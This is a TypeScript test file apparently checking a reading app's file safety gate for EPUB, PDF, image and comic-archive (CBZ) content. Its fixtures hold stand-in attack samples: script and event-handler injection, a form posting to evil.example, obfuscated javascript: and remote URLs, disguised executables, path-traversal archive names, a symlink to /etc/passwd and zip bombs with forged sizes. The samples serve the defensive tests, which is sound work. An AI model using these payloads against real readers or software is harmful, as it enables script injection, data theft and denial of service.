// Test point 1: the server API. Every file from a Source passes the file
// safety gate before the server hands it to the app.
import { strFromU8, strToU8, unzipSync, zipSync, type Zippable } from "fflate";
import { afterEach, describe, expect, it } from "vitest";
import type { ReleaseContent } from "@global-reader/domain";
import { createStandInConnector, type StandInCatalogue } from "../src/index";
import type { Connector } from "../src/index";
import { readSearch } from "./support/search-stream";
import { startTestServer, type TestServer, type TestServerOptions } from "./support/test-server";

let server: TestServer | undefined;
afterEach(async () => {
  await server?.close();
  server = undefined;
});

const SOURCE = "shelf";

/** Starts a server whose only Source has one Release with the given content and files. */
async function serve(
  content: ReleaseContent,
  files: Record<string, Uint8Array | string>,
  options: Omit<TestServerOptions, "connectors"> = {},
) {
  const catalogue: StandInCatalogue = {
    source: { id: SOURCE, name: "Shelf" },
    mediaTypes: ["Book"],
    listings: [],
    releases: [],
    contents: { "release-1": content },
  };
  server = await startTestServer({ ...options, connectors: [createStandInConnector({ catalogue, files })] });
  const token = await server.logIn();
  const res = await server.fetch(`/api/sources/${SOURCE}/releases/release-1/content`, { token });
  expect(res.status).toBe(200);
  const served = (await res.json()) as ReleaseContent;
  const urls = served.kind === "image" ? served.pages.map((p) => p.url) : [served.url];
  return { served, urls, get: (url: string) => server!.fetch(url, { token }) };
}

/** Fetches the Release's single text document through the server. */
async function fetchText(
  format: "epub" | "pdf" | "text",
  bytes: Uint8Array | string,
  options: Omit<TestServerOptions, "connectors"> = {},
) {
  const { urls, get } = await serve({ kind: "text", format, url: "shelf:book" }, { "shelf:book": bytes }, options);
  return get(urls[0]!);
}

async function refusal(res: Response): Promise<string> {
  expect(res.status).toBe(422);
  const body = (await res.json()) as { error: string };
  expect(body.error).toEqual(expect.any(String));
  return body.error;
}

describe("Release content", () => {
  it("points the app at the server, never at the Source", async () => {
    const { urls } = await serve(
      { kind: "image", pages: [{ url: "https://source.example/p1.png" }, { url: "https://source.example/p2.png" }] },
      {},
    );
    expect(urls).toHaveLength(2);
    for (const url of urls) {
      expect(url).toMatch(/^\/api\//);
      expect(url).not.toContain("source.example");
    }
  });

  it("serves files at signed URLs, so an <img> needs no device token, and refuses unsigned ones", async () => {
    const { urls } = await serve({ kind: "image", pages: [{ url: "shelf:p1" }, { url: "shelf:p2" }] }, {
      "shelf:p1": SIGNATURES.png,
      "shelf:p2": SIGNATURES.png,
    });
    expect((await server!.fetch(urls[0]!)).status).toBe(200);
    const first = new URL(urls[0]!, server!.url);
    const second = new URL(urls[1]!, server!.url);
    expect((await server!.fetch(first.pathname)).status).toBe(403);
    expect((await server!.fetch(first.pathname + second.search)).status).toBe(403);
  });

  it("passes plain UTF-8 text through", async () => {
    const res = await fetchText("text", "It is a truth universally acknowledged… ✓");
    expect(res.status).toBe(200);
    expect(res.headers.get("content-type")).toBe("text/plain; charset=utf-8");
    expect(await res.text()).toBe("It is a truth universally acknowledged… ✓");
  });
});

// The first bytes of each accepted kind, as their format specifications define them.
const SIGNATURES = {
  png: bytes([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a], "\0\0\0\rIHDR"),
  jpeg: bytes([0xff, 0xd8, 0xff, 0xe0], "\0\x10JFIF\0"),
  gif: bytes([], "GIF89a\x01\0\x01\0"),
  webp: bytes([], "RIFF\x1a\0\0\0WEBPVP8 "),
  avif: bytes([0, 0, 0, 0x1c], "ftypavif\0\0\0\0avifmif1miaf"),
  pdf: bytes([], "%PDF-1.7\n%\xe2\xe3\xcf\xd3\n1 0 obj\n<<>>\nendobj\n"),
};

function bytes(prefix: number[], rest: string, padding = 32): Uint8Array {
  return new Uint8Array([...prefix, ...[...rest].map((c) => c.charCodeAt(0)), ...new Array(padding).fill(0)]);
}

describe("accepted kinds of file", () => {
  it.each([
    ["PNG", SIGNATURES.png, "image/png"],
    ["JPEG", SIGNATURES.jpeg, "image/jpeg"],
    ["GIF", SIGNATURES.gif, "image/gif"],
    ["WebP", SIGNATURES.webp, "image/webp"],
    ["AVIF", SIGNATURES.avif, "image/avif"],
  ])("passes a %s page through, typed by its contents", async (_kind, page, mimeType) => {
    const { urls, get } = await serve({ kind: "image", pages: [{ url: "shelf:page" }] }, { "shelf:page": page });
    const res = await get(urls[0]!);
    expect(res.status).toBe(200);
    expect(res.headers.get("content-type")).toBe(mimeType);
    expect(res.headers.get("x-content-type-options")).toBe("nosniff");
    expect(new Uint8Array(await res.arrayBuffer())).toEqual(page);
  });

  it("passes a PDF through", async () => {
    const res = await fetchText("pdf", SIGNATURES.pdf);
    expect(res.status).toBe(200);
    expect(res.headers.get("content-type")).toBe("application/pdf");
    expect(new Uint8Array(await res.arrayBuffer())).toEqual(SIGNATURES.pdf);
  });
});

describe("disguised files", () => {
  it("refuses a program dressed up as a page image", async () => {
    const program = bytes([0x4d, 0x5a, 0x90, 0x00], "This program cannot be run in DOS mode.");
    const { urls, get } = await serve(
      { kind: "image", pages: [{ url: "https://source.example/page-1.png" }] },
      { "https://source.example/page-1.png": program },
    );
    expect(await refusal(await get(urls[0]!))).toMatch(/not one of the accepted kinds/);
  });

  it("refuses a web page served as a page image", async () => {
    const page = "<html><script>steal()</script></html>";
    const { urls, get } = await serve({ kind: "image", pages: [{ url: "shelf:page.jpg" }] }, { "shelf:page.jpg": page });
    expect(await refusal(await get(urls[0]!))).toMatch(/expected an image/i);
  });

  it("refuses an SVG image, which can carry scripts", async () => {
    const svg = `<svg xmlns="http://www.w3.org/2000/svg" onload="steal()"></svg>`;
    const { urls, get } = await serve({ kind: "image", pages: [{ url: "shelf:p.svg" }] }, { "shelf:p.svg": svg });
    await refusal(await get(urls[0]!));
  });

  it("refuses a file whose contents are not what the Release says", async () => {
    const res = await fetchText("epub", SIGNATURES.pdf);
    expect(await refusal(res)).toMatch(/expected an EPUB but the file is a PDF/i);
  });

  it("refuses text that is not valid UTF-8", async () => {
    const latin1 = new Uint8Array([0x63, 0x61, 0x66, 0xe9, 0x20, 0x6e, 0x6f, 0x69, 0x72]); // "café noir" in Latin-1
    expect(await refusal(await fetchText("text", latin1))).toMatch(/not one of the accepted kinds/);
  });
});

describe("oversized files", () => {
  const limits = { maxFileBytes: 1024 };

  it("accepts a file within the size limit", async () => {
    const res = await fetchText("text", "a".repeat(1024), { fileLimits: limits });
    expect(res.status).toBe(200);
  });

  it("refuses a file over the size limit", async () => {
    const res = await fetchText("text", "a".repeat(1025), { fileLimits: limits });
    expect(await refusal(res)).toMatch(/larger than the 1 KB limit/);
  });

  it("stops downloading a file that streams past the size limit", async () => {
    let sent = 0;
    const endless = new ReadableStream<Uint8Array>({
      pull(controller) {
        sent += 256;
        controller.enqueue(new Uint8Array(256).fill(0x61));
      },
    });
    const connector = createStandInConnector({
      catalogue: {
        source: { id: SOURCE, name: "Shelf" },
        mediaTypes: ["Book"],
        listings: [],
        releases: [],
        contents: { "release-1": { kind: "text", format: "text", url: "shelf:endless" } },
      },
    });
    connector.fetchFile = async () => new Response(endless);
    server = await startTestServer({ connectors: [connector], fileLimits: limits });
    const token = await server.logIn();

    const content = await server.fetch(`/api/sources/${SOURCE}/releases/release-1/content`, { token });
    const res = await server.fetch(((await content.json()) as { url: string }).url);

    expect(await refusal(res)).toMatch(/larger than the 1 KB limit/);
    expect(sent).toBeLessThan(64 * 1024);
  });
});

/** Builds an EPUB the way the EPUB (OCF) specification lays one out. */
function epub(files: Record<string, string | Uint8Array>): Uint8Array {
  const entries: Zippable = { mimetype: [strToU8("application/epub+zip"), { level: 0 }] };
  const all: Record<string, string | Uint8Array> = {
    "META-INF/container.xml":
      `<?xml version="1.0"?><container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container">` +
      `<rootfiles><rootfile full-path="OEBPS/content.opf" media-type="application/oebps-package+xml"/></rootfiles></container>`,
    ...files,
  };
  for (const [name, data] of Object.entries(all)) entries[name] = typeof data === "string" ? strToU8(data) : data;
  return zipSync(entries);
}

function xhtml(body: string, head = ""): string {
  return (
    `<?xml version="1.0" encoding="utf-8"?>\n<!DOCTYPE html>\n` +
    `<html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops">` +
    `<head><title>Chapter</title>${head}</head><body>${body}</body></html>`
  );
}

async function epubFiles(res: Response): Promise<Record<string, string>> {
  expect(res.status).toBe(200);
  expect(res.headers.get("content-type")).toBe("application/epub+zip");
  const files = unzipSync(new Uint8Array(await res.arrayBuffer()));
  return Object.fromEntries(Object.entries(files).map(([name, data]) => [name, strFromU8(data)]));
}

describe("EPUBs", () => {
  it("passes a harmless EPUB through with its text and pictures intact", async () => {
    const chapter = xhtml(
      `<h1>Chapter 1</h1><p>It is a truth <em>universally</em> acknowledged.</p>` +
        `<img src="../images/plate.png" alt="Plate 1"/><a href="chapter-2.xhtml">Next</a>`,
      `<link rel="stylesheet" href="../style.css"/>`,
    );
    const res = await fetchText("epub", epub({ "OEBPS/text/chapter-1.xhtml": chapter, "OEBPS/images/plate.png": SIGNATURES.png }));
    const files = await epubFiles(res);
    expect(Object.keys(files)[0]).toBe("mimetype");
    expect(files.mimetype).toBe("application/epub+zip");
    const kept = files["OEBPS/text/chapter-1.xhtml"]!;
    expect(kept).toContain("<h1>Chapter 1</h1>");
    expect(kept).toContain("<p>It is a truth <em>universally</em> acknowledged.</p>");
    expect(kept).toContain(`src="../images/plate.png"`);
    expect(kept).toContain(`href="chapter-2.xhtml"`);
    expect(kept).toContain(`href="../style.css"`);
    expect(files["OEBPS/images/plate.png"]).toBe(strFromU8(SIGNATURES.png));
  });

  it("strips scripts, event handlers, forms, embedded objects and remote resources", async () => {
    const chapter = xhtml(
      `<p onclick="steal()" class="lead">Keep this text.</p>` +
        `<script>steal()</script><script src="https://evil.example/x.js"></script>` +
        `<form action="https://evil.example/collect"><p>Form text.</p><input name="password"/><button>Send</button></form>` +
        `<iframe src="https://evil.example/frame"></iframe><object data="movie.swf"></object><embed src="x.swf"/>` +
        `<img src="https://evil.example/tracker.gif" alt="tracker"/><img src="../images/plate.png" onerror="steal()" alt="plate"/>` +
        `<a href="javascript:steal()">bad link</a>` +
        `<svg xmlns="http://www.w3.org/2000/svg"><script>steal()</script><image href="https://evil.example/i.png"/></svg>` +
        `<div style="background: url(https://evil.example/bg.png)">Styled text.</div>`,
      `<script>steal()</script><link rel="stylesheet" href="https://evil.example/s.css"/>` +
        `<style>@import url("https://evil.example/i.css"); body { background: url('https://evil.example/b.png') }</style>` +
        `<meta http-equiv="refresh" content="0; url=https://evil.example/"/><base href="https://evil.example/"/>`,
    );
    const res = await fetchText(
      "epub",
      epub({
        "OEBPS/text/chapter-1.xhtml": chapter,
        "OEBPS/scripts/app.js": "steal()",
        "OEBPS/images/map.svg": `<svg xmlns="http://www.w3.org/2000/svg" onload="steal()"><script>steal()</script><rect width="1" height="1"/></svg>`,
        "OEBPS/style.css": `@import "https://evil.example/i.css"; p { background-image: url(https://evil.example/p.png); color: black }`,
      }),
    );
    const files = await epubFiles(res);

    const everything = Object.values(files).join("\n");
    expect(everything).not.toMatch(/steal\(\)/);
    expect(everything).not.toContain("evil.example");
    expect(everything).not.toMatch(/<(script|form|input|button|iframe|object|embed|meta|base)\b/i);
    expect(everything).not.toMatch(/\son\w+=/i);
    expect(files).not.toHaveProperty("OEBPS/scripts/app.js");

    const kept = files["OEBPS/text/chapter-1.xhtml"]!;
    expect(kept).toContain(`<p class="lead">Keep this text.</p>`);
    expect(kept).toContain("Form text.");
    expect(kept).toContain("Styled text.");
    expect(kept).toContain(`src="../images/plate.png"`);
    expect(files["OEBPS/images/map.svg"]).toContain("<rect");
    expect(files["OEBPS/style.css"]).toContain("color: black");
  });

  it("strips active content hidden behind character references and CSS escapes", async () => {
    const chapter = xhtml(
      `<p>Caf&#233; &amp; tea&#160;time.</p>` +
        `<a href="&#106;avascript:steal()">link</a><img src="&#104;ttps://evil.example/a.png" alt="a"/>` +
        `<div style="background: url(&#104;ttps://evil.example/b.png)">b</div>` +
        `<div style="background: url(\\68ttps://evil.example/c.png)">c</div>`,
    );
    const files = await epubFiles(await fetchText("epub", epub({ "OEBPS/text/chapter-1.xhtml": chapter })));
    const kept = files["OEBPS/text/chapter-1.xhtml"]!;
    expect(kept).not.toContain("evil.example");
    expect(kept).not.toMatch(/avascript/);
    expect(kept).toContain("<p>Caf&#233; &amp; tea&#160;time.</p>");
  });

  it("refuses a ZIP archive that is not an EPUB", async () => {
    const zip = zipSync({ "readme.txt": strToU8("hello") });
    expect(await refusal(await fetchText("epub", zip))).toMatch(/expected an EPUB but the file is a ZIP archive/i);
  });

  it("refuses a damaged EPUB", async () => {
    const whole = epub({ "OEBPS/text/chapter-1.xhtml": xhtml("<p>Text</p>") });
    expect(await refusal(await fetchText("epub", whole.subarray(0, whole.byteLength - 30)))).toMatch(/damaged/i);
  });
});

describe("archive bombs", () => {
  const limits = { maxArchiveEntries: 20, maxUnpackedBytes: 1024 * 1024 };

  it("refuses an EPUB with too many files", async () => {
    const files: Record<string, string> = {};
    for (let i = 0; i < 25; i++) files[`OEBPS/text/${i}.xhtml`] = xhtml(`<p>${i}</p>`);
    expect(await refusal(await fetchText("epub", epub(files), { fileLimits: limits }))).toMatch(/more than 20 files/);
  });

  it("refuses an EPUB that unpacks to more than the limit", async () => {
    const zeros = new Uint8Array(2 * 1024 * 1024);
    const res = await fetchText("epub", epub({ "OEBPS/zeros.bin": zeros }), { fileLimits: limits });
    expect(await refusal(res)).toMatch(/unpacks to more than 1 MB/);
  });

  it("refuses an EPUB that lies about how large its files unpack", async () => {
    const zeros = new Uint8Array(2 * 1024 * 1024);
    const bomb = claimSize(epub({ "OEBPS/zeros.bin": zeros }), "OEBPS/zeros.bin", 100);
    const res = await fetchText("epub", bomb, { fileLimits: limits });
    expect(await refusal(res)).toMatch(/unpacks to more than 1 MB|damaged/);
  });
});

/** Rewrites the uncompressed size a ZIP records for one entry, in both of its headers. */
function claimSize(zip: Uint8Array, name: string, size: number): Uint8Array {
  const out = zip.slice();
  const view = new DataView(out.buffer);
  const encoded = strToU8(name);
  for (let i = 0; i + 4 <= out.byteLength; i++) {
    const signature = view.getUint32(i, true);
    const [sizeAt, nameAt] =
      signature === 0x04034b50 ? [22, 30] : signature === 0x02014b50 ? [24, 46] : [undefined, undefined];
    if (sizeAt === undefined) continue;
    const nameLength = view.getUint16(i + nameAt - 4 - (signature === 0x02014b50 ? 14 : 0), true);
    if (nameLength !== encoded.length) continue;
    if (!encoded.every((b, j) => out[i + nameAt + j] === b)) continue;
    view.setUint32(i + sizeAt, size, true);
  }
  return out;
}

describe("the built-in stand-in Source", () => {
  it.each([
    ["magus-1-en", "image/png"],
    ["pride-1-en", "text/plain; charset=utf-8"],
    ["lamplight-1-en", "image/png"],
  ])("serves Release %s through the gate", async (releaseId, mimeType) => {
    server = await startTestServer();
    const token = await server.logIn();
    const res = await server.fetch(`/api/sources/stand-in/releases/${releaseId}/content`, { token });
    const content = (await res.json()) as ReleaseContent;
    const urls = content.kind === "image" ? content.pages.map((p) => p.url) : [content.url];
    for (const url of urls) {
      const file = await server.fetch(url, { token });
      expect(file.status).toBe(200);
      expect(file.headers.get("content-type")).toBe(mimeType);
    }
  });
});

describe("images fetched through a Connector's fetchImage (covers and pages)", () => {
  const COVER = "https://source.example/cover.jpg";
  const PAGE = "https://source.example/page-1.jpg";

  /** A Source with one Listing whose cover and one page come from the Connector's fetchImage. */
  async function serveImages(image: Uint8Array, options: Omit<TestServerOptions, "connectors"> = {}) {
    const base = createStandInConnector({
      catalogue: {
        source: { id: SOURCE, name: "Shelf" },
        mediaTypes: ["Manga"],
        listings: [
          {
            id: "listing-1",
            title: "Shelf Manga",
            alternateTitles: [],
            mediaType: "Manga",
            authors: [],
            contentRating: "Safe",
            genres: [],
            status: "Ongoing",
          },
        ],
        releases: [],
        contents: { "release-1": { kind: "image", pages: [{ url: PAGE }] } },
      },
    });
    const fetched: string[] = [];
    const connector: Connector = {
      ...base,
      search: async (query) => (await base.search(query)).map((l) => ({ ...l, coverUrl: COVER })),
      fetchImage: async (url) => {
        fetched.push(url);
        return { contentType: "image/jpeg", body: image };
      },
    };
    server = await startTestServer({ ...options, connectors: [connector] });
    const token = await server.logIn();
    const { titles } = await readSearch(await server.fetch("/api/search?q=shelf", { token })).final();
    const coverUrl = titles[0]!.listings[0]!.coverUrl!;
    const content = (await (
      await server.fetch(`/api/sources/${SOURCE}/releases/release-1/content`, { token })
    ).json()) as ReleaseContent;
    const pageUrl = content.kind === "image" ? content.pages[0]!.url : "";
    return { coverUrl, pageUrl, fetched };
  }

  it("passes a real image through, with no device token", async () => {
    const { coverUrl, pageUrl, fetched } = await serveImages(SIGNATURES.jpeg);
    expect(coverUrl).toMatch(/^\/api\/sources\/shelf\/covers\?/);
    for (const url of [coverUrl, pageUrl]) {
      const res = await server!.fetch(url);
      expect(res.status).toBe(200);
      expect(res.headers.get("content-type")).toBe("image/jpeg");
    }
    expect(fetched).toEqual([COVER, PAGE]);
  });

  it("refuses a disguised image, whatever the Connector declared", async () => {
    const { coverUrl, pageUrl } = await serveImages(strToU8("<html><script>steal()</script></html>"));
    expect(await refusal(await server!.fetch(coverUrl))).toMatch(/expected an image/i);
    expect(await refusal(await server!.fetch(pageUrl))).toMatch(/expected an image/i);
  });

  it("refuses an oversized image", async () => {
    const big = new Uint8Array(2048);
    big.set(SIGNATURES.jpeg);
    const { coverUrl, pageUrl } = await serveImages(big, { fileLimits: { maxFileBytes: 1024 } });
    expect(await refusal(await server!.fetch(coverUrl))).toMatch(/larger than the 1 KB limit/);
    expect(await refusal(await server!.fetch(pageUrl))).toMatch(/larger than the 1 KB limit/);
  });
});

// ---- Comic book archives (CBZ) ----

/** Starts a server whose only Source has one Image Chapter delivered as one archive file. */
async function serveComic(archive: Uint8Array, options: Omit<TestServerOptions, "connectors"> = {}) {
  const catalogue: StandInCatalogue = {
    source: { id: SOURCE, name: "Shelf" },
    mediaTypes: ["Manga"],
    listings: [],
    releases: [],
    contents: { "release-1": { kind: "archive", format: "cbz", url: "shelf:issue-1.cbz" } },
  };
  let fetches = 0;
  const connector = createStandInConnector({ catalogue, files: { "shelf:issue-1.cbz": archive } });
  const fetchFile = connector.fetchFile!;
  connector.fetchFile = (url) => {
    fetches++;
    return fetchFile(url);
  };
  server = await startTestServer({ ...options, connectors: [connector] });
  const token = await server.logIn();
  const content = await server.fetch(`/api/sources/${SOURCE}/releases/release-1/content`, { token });
  return { content, token, fetches: () => fetches };
}

/** A page image whose bytes name it, so a test can tell which page it got back. */
function page(label: string): Uint8Array {
  return new Uint8Array([...SIGNATURES.png, ...strToU8(label)]);
}

describe("comic book archives (CBZ)", () => {
  it("serves an Image Chapter delivered as a CBZ as ordinary pages, in natural order, junk left out", async () => {
    const cbz = zipSync({
      "Issue 1/page10.png": page("page10"),
      "Issue 1/page2.png": page("page2"),
      "Issue 1/page1.jpg": page("page1"),
      "ComicInfo.xml": strToU8(`<?xml version="1.0"?><ComicInfo><Title>Issue 1</Title></ComicInfo>`),
      "__MACOSX/Issue 1/._page1.jpg": new Uint8Array([0, 5, 22, 7, 0, 2, 0, 0]),
      "Issue 1/Thumbs.db": new Uint8Array([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]),
      ".DS_Store": new Uint8Array([0, 0, 0, 1, 0x42, 0x75, 0x64, 0x31]),
    });
    const { content, fetches } = await serveComic(cbz);
    expect(content.status).toBe(200);
    const served = (await content.json()) as ReleaseContent;
    expect(served.kind).toBe("image");
    const urls = served.kind === "image" ? served.pages.map((p) => p.url) : [];
    const labels: string[] = [];
    for (const url of urls) {
      expect(url).toMatch(/^\/api\/sources\/shelf\/releases\/release-1\/files\/\d+\?sig=/);
      const res = await server!.fetch(url);
      expect(res.status).toBe(200);
      expect(res.headers.get("content-type")).toBe("image/png");
      labels.push(strFromU8(new Uint8Array(await res.arrayBuffer()).subarray(SIGNATURES.png.byteLength)));
    }
    expect(labels).toEqual(["page1", "page2", "page10"]);
    // The archive is fetched and checked once, then its pages come from the server's cache.
    expect(fetches()).toBe(1);
  });

  it("reads a CBZ whose pages are JPEGs, WebPs and GIFs, each typed by its bytes", async () => {
    const cbz = zipSync({ "a.bin": SIGNATURES.jpeg, "b": SIGNATURES.webp, "c.png": SIGNATURES.gif });
    const { content } = await serveComic(cbz);
    const served = (await content.json()) as ReleaseContent;
    const types: (string | null)[] = [];
    for (const p of served.kind === "image" ? served.pages : []) types.push((await server!.fetch(p.url)).headers.get("content-type"));
    expect(types).toEqual(["image/jpeg", "image/webp", "image/gif"]);
  });

  it.each([
    ["a file that is not a picture", { "1.png": page("1"), "notes.html": strToU8("<p>hi</p>") }, /not a picture \(notes\.html\)/],
    ["a script", { "1.png": page("1"), "run.js": strToU8("steal()") }, /not a picture/],
    ["an SVG page, which can carry scripts", { "1.svg": strToU8(`<svg xmlns="http://www.w3.org/2000/svg" onload="steal()"/>`) }, /not a picture/],
    ["a program, even one named like a leftover", { "1.png": page("1"), "Thumbs.db": bytes([0x4d, 0x5a, 0x90, 0], "This program") }, /holds a program/],
    ["a program named like a page", { "2.png": new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1]) }, /holds a program/],
    ["no pictures at all", { "ComicInfo.xml": strToU8("<ComicInfo/>") }, /holds no pictures/],
  ])("refuses a CBZ holding %s", async (_case, files: Zippable, reason) => {
    const { content } = await serveComic(zipSync(files));
    expect(await refusal(content)).toMatch(reason);
  });

  it.each([
    ["climbs out of its folder", "../../evil.png"],
    ["names an absolute path", "/etc/evil.png"],
    ["names a Windows path", "C:\\evil.png"],
  ])("refuses a CBZ with a file name that %s", async (_case, name) => {
    const { content } = await serveComic(zipSync({ "1.png": page("1"), [name]: page("evil") }));
    expect(await refusal(content)).toMatch(/damaged/i);
  });

  it("refuses a CBZ holding a symbolic link", async () => {
    const link = zipSync({ "1.png": page("1"), "2.png": [strToU8("/etc/passwd"), { os: 3, attrs: (0o120777 << 16) >>> 0 }] });
    expect(await refusal((await serveComic(link)).content)).toMatch(/link to another file/);
  });

  describe("archive bombs", () => {
    it("refuses a CBZ with too many files", async () => {
      const files: Zippable = {};
      for (let i = 0; i < 25; i++) files[`${i}.png`] = page(String(i));
      const { content } = await serveComic(zipSync(files), { fileLimits: { maxArchiveEntries: 20 } });
      expect(await refusal(content)).toMatch(/more than 20 files/);
    });

    it("refuses a CBZ that unpacks to more than the limit", async () => {
      const big = new Uint8Array(2 * 1024 * 1024);
      big.set(SIGNATURES.png);
      const { content } = await serveComic(zipSync({ "1.png": big }), { fileLimits: { maxUnpackedBytes: 1024 * 1024 } });
      expect(await refusal(content)).toMatch(/unpacks to more than 1 MB/);
    });

    it("refuses a CBZ with one page larger than the per-file limit", async () => {
      const big = new Uint8Array(2 * 1024 * 1024);
      big.set(SIGNATURES.png);
      const { content } = await serveComic(zipSync({ "1.png": big }), { fileLimits: { maxArchiveEntryBytes: 1024 * 1024 } });
      expect(await refusal(content)).toMatch(/larger than 1 MB once unpacked/);
    });

    it("refuses a CBZ that lies about how large its pages unpack", async () => {
      const big = new Uint8Array(2 * 1024 * 1024);
      big.set(SIGNATURES.png);
      const bomb = claimSize(zipSync({ "1.png": big }), "1.png", 100);
      const { content } = await serveComic(bomb, { fileLimits: { maxUnpackedBytes: 1024 * 1024 } });
      expect(await refusal(content)).toMatch(/unpacks to more than 1 MB|larger than .* once unpacked|damaged/);
    });
  });

  it.each([
    ["RAR 4 (CBR)", bytes([], "Rar!\x1a\x07\x00"), /RAR comic archives \(CBR\) aren't supported; CBZ and PDF are/],
    ["RAR 5 (CBR)", bytes([], "Rar!\x1a\x07\x01\x00"), /RAR comic archives \(CBR\) aren't supported; CBZ and PDF are/],
    ["7-Zip (CB7)", bytes([0x37, 0x7a, 0xbc, 0xaf, 0x27, 0x1c], ""), /7-Zip comic archives \(CB7\) aren't supported; CBZ and PDF are/],
  ])("refuses a %s archive with a clear reason", async (_kind, archive, reason) => {
    expect(await refusal((await serveComic(archive)).content)).toMatch(reason);
  });

  it("refuses something other than an archive where a CBZ was promised", async () => {
    expect(await refusal((await serveComic(SIGNATURES.pdf)).content)).toMatch(/expected a comic book archive \(CBZ\) but the file is a PDF/i);
  });

  it("refuses a CBZ that does not fit the file size limit", async () => {
    const cbz = zipSync({ "1.png": page("1") }, { level: 0 });
    const { content } = await serveComic(cbz, { fileLimits: { maxFileBytes: 64 } });
    expect(await refusal(content)).toMatch(/larger than the 64 bytes limit/);
  });

  it("keeps unpacked archives up to its cap, dropping the least recently read, and fetches a dropped one again", async () => {
    const issue = (n: number) => zipSync({ "1.png": page(`${n}`.repeat(600)) }, { level: 0 });
    const fetched: string[] = [];
    const connector = createStandInConnector({
      catalogue: {
        source: { id: SOURCE, name: "Shelf" },
        mediaTypes: ["Manga"],
        listings: [],
        releases: [],
        contents: {
          "issue-1": { kind: "archive", format: "cbz", url: "shelf:1.cbz" },
          "issue-2": { kind: "archive", format: "cbz", url: "shelf:2.cbz" },
        },
      },
      files: { "shelf:1.cbz": issue(1), "shelf:2.cbz": issue(2) },
    });
    const fetchFile = connector.fetchFile!;
    connector.fetchFile = (url) => {
      fetched.push(url);
      return fetchFile(url);
    };
    // Room for one unpacked issue, not two.
    server = await startTestServer({ connectors: [connector], comicCacheBytes: 1000 });
    const token = await server.logIn();
    const read = async (releaseId: string) => {
      const res = await server!.fetch(`/api/sources/${SOURCE}/releases/${releaseId}/content`, { token });
      const content = (await res.json()) as ReleaseContent;
      const file = await server!.fetch(content.kind === "image" ? content.pages[0]!.url : "");
      expect(file.status).toBe(200);
      return strFromU8(new Uint8Array(await file.arrayBuffer())).slice(-3);
    };

    expect(await read("issue-1")).toBe("111");
    expect(await read("issue-1")).toBe("111");
    expect(await read("issue-2")).toBe("222");
    expect(await read("issue-1")).toBe("111");
    expect(fetched).toEqual(["shelf:1.cbz", "shelf:2.cbz", "shelf:1.cbz"]);
  });
});
